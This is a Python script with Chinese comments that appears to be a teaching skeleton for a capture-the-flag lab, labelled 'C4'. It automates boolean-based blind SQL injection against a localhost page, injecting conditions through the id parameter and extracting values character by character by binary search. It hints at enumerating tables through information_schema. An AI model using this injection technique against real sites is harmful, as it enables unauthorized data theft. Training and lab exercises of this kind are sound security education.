#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""C4 布尔盲注 · 骨架

这不是答案，是把「一个字符一个字符问」这件苦力活自动化。

页面只有两种状态：
    查询有结果  → 「商品存在：xxx」
    查询没结果  → 「该商品不存在」
所以只要构造一个条件表达式，让它在成立/不成立时分别落到这两种状态，
就能把任意 SQL 表达式的值一位一位问出来。

用法：
    改 BASE，然后 python3 blind_skeleton.py
    下面 read() 里的 SQL 需要你自己补：库名、表名、列名都得先枚举出来。
"""

import sys
import urllib.parse
import urllib.request

BASE = "http://localhost:8112"
MARK_YES = "商品存在"
MARK_NO = "该商品不存在"


def ask(cond):
    """cond 是一段布尔 SQL，比如 "1=1"、"length(database())>3"。返回 True/False。"""
    url = BASE + "/?id=" + urllib.parse.quote("1 AND (%s)" % cond)
    try:
        body = urllib.request.urlopen(url, timeout=8).read().decode("utf-8", "replace")
    except Exception as exc:
        print("请求失败：%s" % exc)
        return False
    return MARK_YES in body


def get_length(expr, hi=80):
    """二分出表达式结果的长度。"""
    lo = 0
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("length(%s) > %d" % (expr, mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def get_char(expr, pos):
    """二分出表达式结果第 pos 个字符的 ASCII。"""
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("ascii(substr(%s,%d,1)) > %d" % (expr, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)


def read(expr):
    n = get_length(expr)
    out = "".join(get_char(expr, i) for i in range(1, n + 1))
    return out


def main():
    # 先做个自检：条件恒真 / 恒假，确认两种状态都能区分开
    print("自检：1=1 → %s，1=2 → %s" % (ask("1=1"), ask("1=2")))
    if not ask("1=1") or ask("1=2"):
        sys.exit("两种状态区分不开，先检查 BASE 和 MARK_YES / MARK_NO。")

    # TODO: 自己枚举出库名 → 表名 → 列名，再读出来
    # 提示：information_schema.schemata / .tables / .columns 都能用同样的方式问
    print("库名：%s" % read("database()"))
    # print("表名：%s" % read("(SELECT table_name FROM information_schema.tables "
    #                        "WHERE table_schema=database() LIMIT 0,1)"))
    # print("答案：%s" % read("(SELECT 列名 FROM 表名 LIMIT 0,1)"))


if __name__ == "__main__":
    main()
